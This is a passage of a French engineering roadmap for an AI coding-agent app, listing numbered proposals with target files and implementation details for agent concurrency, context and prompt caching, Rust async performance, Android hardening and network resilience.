   - **Implémentation technique** : Actuellement, lorsqu'un outil requiert la permission de l'utilisateur (`requires_approval`), le thread de l'agent appelle `rx.recv_timeout(Duration::from_secs(300))` (`engine.rs:463`), bloquant un thread OS pendant 5 minutes. Remplacer ce blocage par une suspension d'état : sauvegarder le `TurnCheckpoint` (messages + `pending_tool_calls`) dans `store.rs`, libérer le worker, et reprendre le tour lors du clic utilisateur sur « Approuver / Refuser » (que l'approbation vienne de l'UI Desktop ou d'une notification push sur le téléphone mobile).

7. **Bus de messagerie inter-agents typé (`PubSub` & boîte aux lettres bornée) pour le mode Swarm**
   - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:640-730` et `crates/canvas-desktop/src/tools.rs:2850-2960` (`send_agent_message`, `read_agent_messages`)
   - **Implémentation technique** : Remplacer le stockage des messages inter-agents dans un simple vecteur en mémoire non borné par un registre `SwarmMailbox` avec `VecDeque<AgentEnvelope>` borné (capacité 64 messages par destinataire), accusé de réception (`ack`), filtrage par sujet (`topic: Discovery | FileLock | Conflict | ReviewResult`), et un système de verrouillage coopératif de fichiers (`acquire_file_lease(path, agent_id)`) empêchant deux sous-agents `coder` d'écraser simultanément le même fichier dans le même worktree.

8. **Isolation automatique des sous-agents `coder` par Git Worktree éphémère avec fusion vérifiée**
   - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:841-940` (`spawn_subagent`) et `crates/canvas-desktop/src/github.rs:1380-1490`
   - **Implémentation technique** : Lorsque plusieurs sous-agents ayant le rôle `coder` sont lancés en parallèle via `spawn_subagents_parallel` (`engine.rs:1058`), créer automatiquement un worktree Git isolé dans `<data_dir>/worktrees/<subagent_id>` (via `git worktree add --detach`), exécuter le sous-agent dans ce répertoire isolé, puis à la fin du sous-agent, générer un patch unifié (`git diff`) et vérifier avec `git apply --check` avant de l'appliquer proprement dans le workspace principal.

9. **Boucle d'auto-vérification incrémentale pilotée par diagnostics (`IncrementalVerifier`)**
   - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:1730-1850` (`run_auto_verify`)
   - **Implémentation technique** : Au lieu d'attendre la fin complète du tour d'agent pour lancer `cargo check` / `tsc` / `pytest` en bloc, déclencher une vérification incrémentale légère en arrière-plan dès qu'un lot d'outils modifiant des fichiers (`write_file`, `edit_file`, `multi_edit`, `apply_patch`) se termine, en parsant la sortie JSON du compilateur (`cargo check --message-format=json`) pour injecter uniquement les erreurs exactes (fichier, ligne, colonne, code d'erreur) dans le `ToolResult` suivant.

10. **Arrêt gracieux (`GracefulShutdown`) avec sauvegarde atomique des tours en vol**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/main.rs:80-140`, `crates/canvas-desktop/src/app/mod.rs` (`on_exit`) et `crates/canvas-desktop/src/mcp.rs:600-630`
    - **Implémentation technique** : Implémenter `eframe::App::on_exit` dans `MashFlowApp` pour : (1) déclencher le `CancellationToken` global de tous les tours actifs, (2) marquer tous les événements `StepStatus::Running` comme `StepStatus::Pending` ou `Error("Interrupted by app shutdown")` dans `store.rs`, (3) envoyer `shutdown` aux processus serveurs MCP (`mcp::shutdown_all()`) et tuer proprement les arbres de processus enfants avant de quitter.

---

### Catégorie 2 : Gestion du Contexte, Mémoire & Prompts (11 à 20)

11. **Activation du Prompt Caching natif Anthropic (`cache_control: {"type": "ephemeral"}`) et OpenAI/Gemini**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs:845-965` (`stream_anthropic`) et `670-840` (`stream_openai_compat`)
    - **Implémentation technique** : Dans `stream_anthropic`, le prompt système (`system`), les définitions des 30+ outils (`tools`) et les premiers messages d'historique sont renvoyés sous forme de texte brut à chaque étape d'agent (jusqu'à 250 fois par tour !). Structurer le champ `system` en tableau de blocs avec `"cache_control": {"type": "ephemeral"}`, marquer le dernier outil de la liste `tools` avec `"cache_control": {"type": "ephemeral"}`, et placer un marqueur de cache sur l'avant-dernier tour utilisateur, réduisant de **80 % à 90 %** le coût en tokens d'entrée et la latence TTFT dès la 2e étape d'outil.

12. **Compteur de tokens BPE exact (`tiktoken-rs` / estimateur calibré par famille de modèle)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:193-240` (`estimate_tokens`)
    - **Implémentation technique** : Remplacer l'approximation grossière `text.len() / 4` actuelle par un tokeniseur précis (ou un estimateur hybride distinguant le code source / JSON où le ratio est de ~2,6 octets/token de la prose en français/anglais où il est de ~4,1 octets/token, plus le coût fixe par `ToolCall` et par image calculé selon les dimensions réelles en tuiles de $512 \times 512$).

13. **Élagage sélectif des sorties d'outils anciennes (`ObservationMasking`) avant compaction**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:242-330` (`compact_history_if_needed`)
    - **Implémentation technique** : Avant de déclencher un appel LLM coûteux de résumé de conversation, appliquer une passe d'*Observation Masking* sans perte de structure : pour tous les événements `OpenHandsEvent::ToolResult` vieux de plus de $N = 6$ étapes dont la sortie dépasse 1 500 octets (ex: anciens `read_file`, `grep`, `run_command`), remplacer le corps volumineux dans le payload envoyé au LLM par un condensé `[Sortie d'outil masquée (étape #k, 142 lignes de 'src/engine.rs' lues) — ré-appelez read_file si nécessaire]` tout en conservant l'événement intact sur disque dans `store.rs`.

14. **Déduplication des lectures de fichiers redondantes dans la fenêtre de contexte (`FileReadDeduplicator`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:1350-1460` (`build_messages_from_events`)
    - **Implémentation technique** : Lors de la construction du vecteur `Vec<ChatMessage>` envoyé au LLM, si le même fichier (`path` + plage de lignes) a été lu plusieurs fois au cours de la conversation via `read_file` ou si ce fichier a été modifié depuis par `edit_file`/`write_file`, remplacer les résultats des anciens appels `read_file` obsolètes par `[Contenu obsolète de <path> — voir la lecture/modification plus récente à l'étape #m]`, économisant des dizaines de milliers de tokens par session.

15. **Troncature intelligente milieu-de-texte (*Middle-Out Truncation*) préservant l'en-tête et la fin des traces d'erreurs**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs:60-110` (`truncate_output`)
    - **Implémentation technique** : Actuellement, la troncature coupe uniquement la fin de la chaîne (`&s[..max_bytes]`). Or, dans une sortie de compilation (`cargo test`, `npm run build`, traceback Python/Rust), le résumé de l'erreur finale et le code de retour se trouvent **tout à la fin** de la sortie ! Implémenter `truncate_middle_out(s: &str, head_bytes: usize, tail_bytes: usize)` qui conserve les premiers 40 % d'octets, insère `\n... [X lignes / Y octets omis au milieu] ...\n`, et conserve les derniers 60 % d'octets (en respectant les frontières de lignes et de caractères UTF-8 via `floor_char_boundary`).

16. **Index symbolique léger du dépôt (`RepoMap` par AST / expressions régulières structurelles)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:334-420` (`build_system_prompt`) et `crates/canvas-desktop/src/code_review.rs`
    - **Implémentation technique** : Générer et mettre en cache (invalidé par `mtime` des fichiers) une carte compacte du workspace (`RepoMap` de ~1 500 tokens max) listant l'arborescence des modules et les signatures publiques (`pub struct`, `pub enum`, `pub trait`, `pub fn`, `export function`, `class`) injectée dans le bloc de contexte système. Cela évite à l'agent de dépenser 5 à 10 tours d'outils `list_files` et `grep` au début de chaque nouvelle conversation.

17. **Mémoire épisodique hybride BM25 + Vecteurs locaux quantifiés (`store.rs` + `tools.rs`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/tools.rs:2510-2620` (`memory_save`, `memory_search`, `memory_list`) et `crates/canvas-desktop/src/store.rs`
    - **Implémentation technique** : Actuellement, `memory_search` effectue une simple recherche de sous-chaîne insensible à la casse (`to_lowercase().contains(&query)`). Remplacer ce mécanisme par un index inversé BM25 tokenisé (avec pondération du titre, des tags et de la récence temporelle) stocké par workspace et globalement, permettant à l'agent de retrouver des souvenirs pertinents même lorsque les mots-clés exacts diffèrent.

18. **Système d'épinglage de contexte (`ContextPinning`) contrôlable par l'utilisateur et l'agent**
    - **Module / Fichier ciblé** : `crates/openhands-types/src/event.rs`, `crates/canvas-desktop/src/engine.rs:242-330` et `crates/canvas-desktop/src/app/mod.rs`
    - **Implémentation technique** : Ajouter un booléen `pinned: bool` sur `OpenHandsEvent` et une liste `pinned_files: Vec<PathBuf>` sur `Conversation`. Lorsqu'une compaction automatique (`compact_history_if_needed`) se produit, garantir que les événements épinglés (architecture décidée, contraintes critiques de l'utilisateur) et les fichiers épinglés ne sont jamais résumés ni purgés de la fenêtre de contexte active.

19. **Budget de tokens dynamique par étape et garde-fou de coût financier (`CostBudgetGuard`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:1485-1560` et `crates/openhands-types/src/settings.rs`
    - **Implémentation technique** : Ajouter dans `AppSettings` un plafond de coût par tour (`max_turn_cost_usd: Option<f64>`) et un plafond de tokens (`max_turn_tokens: Option<u64>`). À chaque étape de `run_turn_blocking`, cumuler les tokens réels retournés par l'API (`usage.prompt_tokens`, `usage.completion_tokens`, `usage.cache_read_input_tokens`) et interrompre proprement la boucle en demandant confirmation à l'utilisateur si le seuil budgétaire est atteint.

20. **Assemblage déterministe des prompts système pour maximiser le taux de hit du KV-Cache**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:334-420` (`build_system_prompt`) et `crates/canvas-desktop/src/tools.rs:115-750` (`definitions`)
    - **Implémentation technique** : Les moteurs d'inférence LLM (Anthropic, OpenAI, vLLM, Gemini) invalident leur préfixe de KV-Cache dès qu'un seul octet change au début du prompt. Ordonner de manière 100 % déterministe les définitions d'outils (`tools::definitions` + outils MCP triés par nom lexicographique), retirer tout horodatage dynamique (heure/seconde courante) du début du `system_prompt`, et reléguer les métadonnées volatiles (`git status` courant, état des sous-agents) dans un bloc `<environment_context>` en fin d'historique.

---

### Catégorie 3 : Runtime Async, Concurrence & Performance Rust (21 à 30)

21. **Migration complète du moteur vers un Runtime `tokio` unifié et suppression de `reqwest::blocking`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/Cargo.toml:24-25`, `crates/canvas-desktop/src/llm.rs`, `crates/canvas-desktop/src/engine.rs` et `crates/canvas-desktop/src/mcp.rs`
    - **Implémentation technique** : Initialiser un unique `tokio::runtime::Runtime` multi-thread (avec 2 à 4 worker threads sur mobile, `num_cpus` sur desktop) dans `main.rs`. Convertir `llm::stream_chat`, `engine::run_turn_blocking` et `mcp::McpClient` en fonctions `async fn` utilisant `reqwest::Client` asynchrone et `tokio::process::Command`. Cela élimine la création de centaines de threads OS (`std::thread::spawn`) et rentabilise la dépendance `tokio` déjà compilée dans le binaire.

22. **Élimination du verrou bloquant global `ENGINE` dans `browser.rs` via `ArcSwap` / acteurs asynchrones**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/browser.rs:172-214, 431, 1484-1607`
    - **Implémentation technique** : Remplacer `static ENGINE: OnceLock<Mutex<NativeBrowserEngine>>` par un acteur dédié recevant des commandes (`BrowserCmd::Navigate`, `BrowserCmd::Click`, `BrowserCmd::NewTab`) sur un canal et publiant après chaque mutation un snapshot immuable `Arc<BrowserUiState>` dans un `arc_swap::ArcSwap<BrowserUiState>` (ou un `RwLock` qui n'est jamais détenu pendant les requêtes HTTP ni pendant les captures d'écran). Le thread UI `egui` lit ce snapshot en $O(1)$ sans jamais bloquer.

23. **Coalescence temporelle (16 ms / 60 Hz) des événements `EngineMsg::Stream` et `EngineMsg::Reasoning`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:1190-1215` et `crates/canvas-desktop/src/app/mod.rs:1165-1240`
    - **Implémentation technique** : Au lieu d'envoyer un message `Msg::Engine(EngineMsg::Stream(conv_id.clone(), chunk.to_string()))` sur le canal MPSC pour chaque fragment SSE de 2 ou 3 octets (ce qui génère des milliers d'allocations de `String` et de réveils du thread UI par seconde), accumuler les fragments dans un tampon local par tour et n'émettre vers l'UI qu'une fois toutes les `16 ms` (ou dès que le tampon dépasse 1 Kio).

24. **Index en mémoire des conversations et sous-agents (`StoreMemoryIndex`) pour supprimer les `fs::read_dir` en boucle**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/store.rs:527-609`, `crates/canvas-desktop/src/engine.rs:607-637` et `crates/canvas-desktop/src/app/mod.rs:5492`
    - **Implémentation technique** : Maintenir en mémoire un index `RwLock<BTreeMap<String, ConversationSummary>>` mis à jour de façon incrémentale lors de `save_conversation_meta` et `append_event` (en incrémentant un compteur atomique `event_count` en RAM au lieu d'exécuter `fs::read_dir` sur `events/` dans `count_events` à `store.rs:583`). `list_subagent_summaries` devient alors une lecture mémoire instantanée en moins de 5 microsecondes au lieu de centaines d'opérations disque par frame.

25. **Démultiplexeur JSON-RPC mono-lecteur pour les serveurs MCP (`McpStdioTransport`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/mcp.rs:436-577`
    - **Implémentation technique** : Supprimer le `std::thread::spawn` par requête dans `McpClient::read_message` (`mcp.rs:560`). À la création de `McpClient::spawn` (`L497`), démarrer une unique tâche/thread de lecture sur `ChildStdout` qui parse chaque ligne JSON-RPC, extrait son `"id"` et l'envoie dans un `oneshot::Sender<Value>` enregistré dans une table `Mutex<HashMap<u64, oneshot::Sender<Value>>>`. En cas de timeout d'un appel d'outil, l'entrée `id` est simplement retirée de la `HashMap` sans jamais bloquer ni corrompre le flux `stdout`.

26. **Exécution parallèle bornée des appels d'outils par `Semaphore` et graphe de dépendances par fichier**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:944-1055` (`execute_readonly_batch_parallel`)
    - **Implémentation technique** : Remplacer le `std::thread::spawn` non borné de `execute_readonly_batch_parallel` par un pool borné (max 8 workers simultanés via `Semaphore` ou `rayon::ThreadPool`). Étendre la parallélisation aux outils d'écriture (`write_file`, `edit_file`) lorsque leurs chemins canoniques ciblent des fichiers distincts (`HashSet<PathBuf>` disjoints), tout en sérialisant automatiquement les opérations touchant le même fichier.

27. **Utilisation de `Arc<str>` et `Cow<'static, str>` dans `OpenHandsEvent`, `ToolCall` et `ChatMessage`**
    - **Module / Fichier ciblé** : `crates/openhands-types/src/event.rs`, `crates/canvas-desktop/src/llm.rs:14-60` et `crates/canvas-desktop/src/engine.rs:1350-1460`
    - **Implémentation technique** : À chaque étape de la boucle d'agent (jusqu'à 250 étapes), `build_messages_from_events` clone l'intégralité du contenu textuel de tous les événements précédents (`event.content.clone()`, `tc.arguments.to_string()`, `conv_id.clone()`). Utiliser `Arc<str>` pour les identifiants (`conv_id`, `tool_call_id`, `model_id`) et partager le contenu des messages historiques via `Arc<str>` pour transformer des copies de plusieurs mégaoctets à chaque tour en simples incréments de compteur de référence atomique.

28. **Pré-compilation globale de toutes les expressions régulières via `std::sync::LazyLock<Regex>`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/browser.rs:635, 736, 745, 757`, `crates/canvas-desktop/src/code_review.rs` et `crates/canvas-desktop/src/tools.rs`
    - **Implémentation technique** : Remplacer tous les appels dynamiques `Regex::new(...).unwrap()` dans `browser.rs` (`extract_attr`, `strip_tags`, `parse_and_layout_html`) par des constantes statiques `static RE_STRIP_TAGS: LazyLock<Regex> = LazyLock::new(|| Regex::new(...).expect("valid regex"));` et un parseur d'attributs HTML sans allocation de regex par attribut.

29. **Pipeline de lecture SSE zéro-allocation par réutilisation de tampon (`BytesMut` / `read_until`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs:1158-1370`
    - **Implémentation technique** : Dans `read_sse_lines`, `stream_openai_compat`, `stream_anthropic` et `stream_gemini`, éviter d'allouer un nouveau `String` par ligne SSE (`line.trim().to_string()`) et de re-parser les événements vides ou `keep-alive`. Traiter la tranche `&str` empruntée directement depuis le buffer de lecture réutilisé et désérialiser avec `serde_json::from_str::<SseChunkBorrowed<'_>>(data)` en utilisant des emprunts `Cow<'a, str>` pour les deltas de texte.

30. **Mise en cache de la mise en page Markdown et des diffs colorés dans l'interface `egui`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/app/mod.rs:4700-5200`
    - **Implémentation technique** : En mode immédiat (`egui`), re-parser le Markdown et recalculer les diffs ligne par ligne de tous les messages visibles à 60 FPS consomme un temps CPU important. Introduire un cache `LruCache<(u64, u32), ParsedMessageLayout>` indexé par `(hash(event.content), available_width_px)` afin de ne calculer les `LayoutJob` de coloration syntaxique et de diffs qu'une seule fois par message.

---

### Catégorie 4 : Optimisation & Intégration Mobile Native (31 à 40)

31. **Profil de compilation `[profile.release]` et `[profile.mobile-release]` ultra-optimisé dans `Cargo.toml`**
    - **Module / Fichier ciblé** : `Cargo.toml` (racine du workspace)
    - **Implémentation technique** : Le `Cargo.toml` racine ne définit actuellement aucun profil `[profile.release]`. Ajouter :
      ```toml
      [profile.release]
      lto = "thin"
      codegen-units = 1
      panic = "abort"
      strip = "symbols"
      opt-level = "s"
      ```
      Cela réduit la taille du binaire et de la future bibliothèque `.so` Android de **35 % à 50 %**, supprime les tables de déroulement de pile (`eh_frame` inutiles avec `panic = "abort"`) et améliore les performances d'exécution.

32. **Création d'un pont FFI `UniFFI` / `JNI` avec barrière `std::panic::catch_unwind` systématique**
    - **Module / Fichier ciblé** : Nouvelle crate `crates/mashflow-ffi/src/lib.rs` et `mobile/android/src/com/novatool/mashflow/MainActivity.java`
    - **Implémentation technique** : Exposer les fonctions clés du harnais Rust (`start_agent_turn`, `cancel_turn`, `approve_tool`, `list_conversations`, `run_code_review`) via `uniffi` (ou `jni`). Encapsuler **chaque** fonction exportée `extern "C"` dans `std::panic::catch_unwind(AssertUnwindSafe(|| ...))` convertissant tout panic Rust en exception Java/Kotlin propre ou en `Result::Err(FfiError::InternalPanic)`, car un panic traversant une frontière FFI C/JNI provoque un `SIGABRT` immédiat de l'application Android/iOS.

33. **Injection des répertoires de bac à sable Android/iOS (`Context.getFilesDir()`, `getCacheDir()`) dans `store.rs`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/store.rs:26-48` (`data_dir`) et `crates/canvas-desktop/src/providers.rs:1940-1960`
    - **Implémentation technique** : Sur Android et iOS, `dirs::data_dir()` retourne `None` ou un chemin inaccessible en écriture à cause du sandboxing SELinux d'Android (`u:r:untrusted_app`). Ajouter une fonction d'initialisation `pub fn init_storage_paths(data_dir: PathBuf, cache_dir: PathBuf)` stockée dans un `OnceLock<StoragePaths>`, appelée dès `Application.onCreate()` sur Android avec `context.getFilesDir().getAbsolutePath()` et `context.getCacheDir().getAbsolutePath()`.

34. **Rendu adaptatif de la mascotte 3D (`FlowyWidget`) et mise en veille énergétique sur batterie/inactivité**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/flowy.rs:329-555, 840-855` et `crates/canvas-desktop/src/app/mod.rs:5490-5505`
    - **Implémentation technique** :
      1. Supprimer le `ctx.request_repaint_after(Duration::from_millis(16))` inconditionnel lorsque `FlowyState::Idle` : passer à `250 ms` (4 FPS) au repos et `0 FPS` (image mise en cache dans une `egui::TextureHandle`) lorsque la fenêtre n'a pas le focus ou est minimisée.
      2. Réduire la résolution interne du raymarching de $200 \times 200$ à $96 \times 96$ avec interpolation bilinéaire matérielle et pré-calculer une table LUT pour la géométrie des pétales.

35. **Service Android de premier plan (`ForegroundService`) et `WakeLock` borné pendant l'exécution d'un tour d'agent**
    - **Module / Fichier ciblé** : `mobile/android/AndroidManifest.xml` et `mobile/android/src/com/novatool/mashflow/MainActivity.java`
    - **Implémentation technique** : Créer un `AgentExecutionService extends Service` déclaré avec `android:foregroundServiceType="dataSync|connectedDevice"` affichant une notification Android persistante avec progression de l'étape courante (`Étape 4/15 : Exécution de edit_file...`) et un bouton d'action rapide « Arrêter ». Acquérir un `PowerManager.WakeLock` (`PARTIAL_WAKE_LOCK`) avec un timeout strict de 10 minutes uniquement pendant qu'un tour d'agent est actif, afin que l'extinction de l'écran n'interrompe plus les flux LLM ou les workflows GitHub Actions.

36. **Chiffrement matériel des secrets via `AndroidKeyStore` (`AES/GCM/NoPadding`) dans `MainActivity.java`**
    - **Module / Fichier ciblé** : `mobile/android/src/com/novatool/mashflow/MainActivity.java:347-387, 510-529`
    - **Implémentation technique** : Générer au premier lancement une clé secrète AES-256 non extractible dans le fournisseur `"AndroidKeyStore"` (`KeyGenParameterSpec.Builder("mashflow_master_key", PURPOSE_ENCRYPT | PURPOSE_DECRYPT).setBlockModes(KeyProperties.BLOCK_MODE_GCM).setEncryptionPaddings(KeyProperties.ENCRYPTION_PADDING_NONE)`). Dans `NativeBridge.writeSettings` et `readSettings`, chiffrer et déchiffrer automatiquement les champs `aiApiKey`, `githubToken` et `bridgeToken` avec un IV aléatoire de 12 octets avant toute persistance dans `SharedPreferences` ou `mashflow-settings.json`.

37. **Durcissement de `MainActivity.java` et `AndroidManifest.xml` (Désactivation du debug WebView forcé & `network_security_config`)**
    - **Module / Fichier ciblé** : `mobile/android/AndroidManifest.xml:33-46` et `mobile/android/src/com/novatool/mashflow/MainActivity.java:86-93`
    - **Implémentation technique** :
      1. Supprimer la variable `forceWebViewDebug` dans `MainActivity.java:89` pour que `WebView.setWebContentsDebuggingEnabled(true)` ne puisse jamais être activé sur un APK signé en release.
      2. Ajouter `android:allowBackup="false"` dans `<application>`.
      3. Remplacer `android:usesCleartextTraffic="true"` global par un fichier `res/xml/network_security_config.xml` n'autorisant le HTTP clair que vers `127.0.0.1`, `localhost` et la plage CGNAT Tailscale (`100.64.0.0/10`) ou LAN privé, tout en imposant HTTPS (TLS 1.2+) pour tous les appels API publics.

38. **Remplacement de `AssetServer.java` (`127.0.0.1:18923`) par `WebViewAssetLoader` officiel d'Android**
    - **Module / Fichier ciblé** : `mobile/android/src/com/novatool/mashflow/AssetServer.java` et `MainActivity.java:105-185`
    - **Implémentation technique** : Actuellement, `AssetServer.java` ouvre un socket TCP `ServerSocket` sur `127.0.0.1:18923` accessible à tous les processus locaux du téléphone et implémente un parseur HTTP/1.1 manuel. Le remplacer par l'interception native `WebViewClient.shouldInterceptRequest(WebView view, WebResourceRequest request)` servant directement les fichiers depuis `getAssets().open(...)` sous l'origine virtuelle sécurisée `https://appassets.androidplatform.net/`. Cela élimine totalement le port TCP local ouvert, la consommation du thread serveur et toute surface d'attaque DNS Rebinding / SSRF local.

39. **Téléchargement et vérification d'intégrité cryptographique (SHA-256 + Signature APK) des mises à jour mobiles**
    - **Module / Fichier ciblé** : `mobile/android/src/com/novatool/mashflow/MainActivity.java:545-638` (`downloadApk`, `installApkFile`) et `mobile/app/js/lib/updater.js`
    - **Implémentation technique** : Modifier `NativeBridge.downloadApk(String url, String expectedSha256)` pour calculer à la volée le condensat `MessageDigest.getInstance("SHA-256")` pendant la lecture du `InputStream`. Si le hash final diffère de `expectedSha256` (ou si `PackageManager.getPackageArchiveInfo` indique que le certificat de signature de l'APK téléchargé ne correspond pas au certificat de l'application installée), supprimer immédiatement `update.apk` et refuser l'installation.

40. **Abstraction multi-plateforme des polices (`theme.rs`), du sélecteur de dossier (`folder_picker.rs`) et de l'audio (`speech.rs`)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/theme.rs:32-75`, `crates/canvas-desktop/src/folder_picker.rs` et `crates/canvas-desktop/src/speech.rs`
    - **Implémentation technique** : Dans `theme.rs`, utiliser des listes de polices de repli par OS (`#[cfg(target_os = "windows")]`, `#[cfg(target_os = "android")]` → `/system/fonts/Roboto-Regular.ttf`, `/system/fonts/NotoColorEmoji.ttf`, `/system/fonts/DroidSansMono.ttf`, `#[cfg(target_os = "linux")]` → `/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf`). Dans `folder_picker.rs`, ajouter le support de `xdg-open` / `zenity` sous Linux et `osascript` sous macOS lorsque `#[cfg(not(target_os = "windows"))]`.

---

### Catégorie 5 : Réseau, Streaming & Résilience Hors-Ligne (41 à 50)

41. **Client HTTP singleton avec mutualisation de connexions (`Connection Pool`), Keep-Alive TCP et HTTP/2 adaptatif**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs:348-367` (`http_client`) et `crates/canvas-desktop/src/providers.rs`
    - **Implémentation technique** : Enrichir `http_client()` dans `llm.rs:348` avec `.pool_max_idle_per_host(8)`, `.pool_idle_timeout(Duration::from_secs(90))`, `.tcp_keepalive(Duration::from_secs(30))`, et `.http2_keep_alive_interval(Duration::from_secs(20))` (plus `.http2_keep_alive_while_idle(true)`). Sur un réseau mobile 4G/5G où les passerelles NAT d'opérateurs ferment silencieusement les connexions TCP inactives au bout de 45 secondes pendant qu'un modèle à raisonnement (`o3`, `claude-sonnet-4`, `deepseek-r1`) réfléchit, les trames PING HTTP/2 et TCP keepalive maintiennent le tunnel actif et évitent les coupures de stream.

42. **Retry intelligent avec Backoff Exponentiel, Full Jitter et respect de l'en-tête HTTP `Retry-After`**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs:369-425` (`MAX_RETRIES`, `stream_chat_with_retry`)
    - **Implémentation technique** : La constante `MAX_RETRIES` à `llm.rs:369` génère actuellement un avertissement `dead_code` car elle n'est même pas utilisée ! Implémenter une politique de retry résiliente sur les codes HTTP `408`, `429` (Rate Limit), `500`, `502`, `503`, `504` et `529` (Anthropic Overloaded) : lire d'abord l'en-tête `Retry-After` ou `x-ratelimit-reset-requests` de la réponse HTTP ; à défaut, calculer un délai $d = \min(D_{\max}, D_0 \cdot 2^{\text{attempt}}) \times \text{Uniform}(0.5, 1.5)$ avant de relancer la requête.

43. **Reprise de flux SSE interrompu à mi-parcours (`StreamContinuation` par préfixe d'assistant)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs:1158-1370` et `crates/canvas-desktop/src/engine.rs:1500-1575`
    - **Implémentation technique** : Lorsqu'une connexion SSE se coupe au bout de 2 000 tokens générés (par exemple lors d'un passage dans l'ascenseur ou d'un basculement Wi-Fi → 5G), au lieu de jeter tout le texte déjà streamé et de recommencer à zéro, conserver le tampon partiel `partial_assistant_text` accumulé et relancer l'appel LLM en pré-remplissant le dernier message assistant (`assistant prefill` supporté nativement par Anthropic et les serveurs OpenAI-compatibles) afin que le modèle reprenne la génération exactement à l'endroit de la coupure.

44. **Chaîne de basculement automatique Multi-Providers (`ProviderFailoverChain`) avec disjoncteur (*Circuit Breaker*)**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/providers.rs:212-340` et `crates/canvas-desktop/src/engine.rs:1310-1340`
    - **Implémentation technique** : Maintenir par fournisseur (`ProviderId`) un disjoncteur `CircuitBreaker` (`Closed`, `Open { until: Instant }`, `HalfOpen`) suivant les échecs consécutifs (quotas épuisés, pannes 5xx). Lorsque le fournisseur primaire passe à l'état `Open`, basculer automatiquement le tour en cours vers le fournisseur de secours configuré (ex: Anthropic direct → OpenRouter → Gemini / GitHub Copilot) en adaptant à la volée le format des messages et des outils.

45. **Détection proactive des changements de réseau sur Android (`ConnectivityManager.NetworkCallback`) et réinitialisation du pool TCP**
    - **Module / Fichier ciblé** : `mobile/android/src/com/novatool/mashflow/MainActivity.java` et `mobile/app/js/lib/pc-client.js:126-163`
    - **Implémentation technique** : Enregistrer un `ConnectivityManager.NetworkCallback` dans `MainActivity.onCreate()` qui écoute `onAvailable(Network)`, `onLost(Network)` et `onCapabilitiesChanged`. Dès que le téléphone change d'interface réseau (Wi-Fi ↔ 4G/5G ou reconnexion du tunnel VPN Tailscale), notifier immédiatement la WebView (`window.dispatchEvent(new CustomEvent('mashflow:network-changed'))`) et le moteur Rust pour purger les sockets TCP morts du pool HTTP et relancer instantanément `pcClient.checkHealth()` sans attendre l'expiration des timers de 30 secondes.

46. **Synchronisation différentielle par curseur d'événements (`last_event_seq`) entre Mobile et PC Bridge**
    - **Module / Fichier ciblé** : `mobile/bridge/bridge.py:180-310` et `mobile/app/js/lib/pc-client.js:40-125`
    - **Implémentation technique** : Actuellement, `GET /api/conversations/<id>` dans `bridge.py` relit et renvoie **l'intégralité des événements** de la conversation à chaque rafraîchissement mobile, ce qui représente plusieurs mégaoctets de JSON sur une longue session de code. Ajouter le paramètre `?after_seq=<usize>` dans `bridge.py` (en tirant parti de la numérotation séquentielle des fichiers `00001.json`, `00002.json` de `store.rs:556`) pour ne transmettre sur le réseau mobile que les nouveaux événements créés depuis le dernier numéro de séquence connu du téléphone.

47. **File d'attente locale hors-ligne (`OutboxQueue`) avec rejeu idempotent (`Idempotency-Key`)**
    - **Module / Fichier ciblé** : `mobile/app/js/lib/state.js`, `mobile/app/js/lib/pc-client.js` et `crates/canvas-desktop/src/store.rs`
    - **Implémentation technique** : Lorsque l'utilisateur envoie un prompt sur mobile alors que la connexion réseau (ou le tunnel Tailscale vers le PC) est momentanément indisponible, persister la requête dans une file `pending_outbox` locale munie d'un UUID `client_message_id`. Dès le retour de la connectivité, drainer la file en envoyant `X-Idempotency-Key: <client_message_id>` au pont PC ou au moteur local, qui vérifie que cet UUID n'a pas déjà été inséré dans `events/` avant de démarrer le tour.

48. **Validation structurelle et réparation incrémentale des JSON d'appels d'outils tronqués en streaming**
    - **Module / Fichier ciblé** : `crates/canvas-desktop/src/llm.rs:1254-1258, 1350-1356`
    - **Implémentation technique** : Supprimer le fallback dangereux `.unwrap_or_else(|_| json!({ "raw": args_str }))` dans `llm.rs`. Implémenter `parse_tool_arguments(tool_name: &str, raw_json: &str, finish_reason: Option<&str>) -> Result<Value, ToolParseError>` : si `raw_json.trim().is_empty()`, retourner `Ok(json!({}))` ; sinon, si `serde_json::from_str` échoue, marquer explicitement le `ToolCall` avec une métadonnée d'erreur `_parse_error` afin que `engine.rs` court-circuite l'exécution de l'outil et renvoie au LLM l'erreur syntaxique exacte (`line`, `column`, `finish_reason`) pour auto-correction immédiate.

49. **Remplacement du serveur Python Windows-only `bridge.py` par un serveur Rust natif multi-plateforme intégré**
    - **Module / Fichier ciblé** : `mobile/bridge/bridge.py` et `crates/canvas-desktop/src/main.rs`
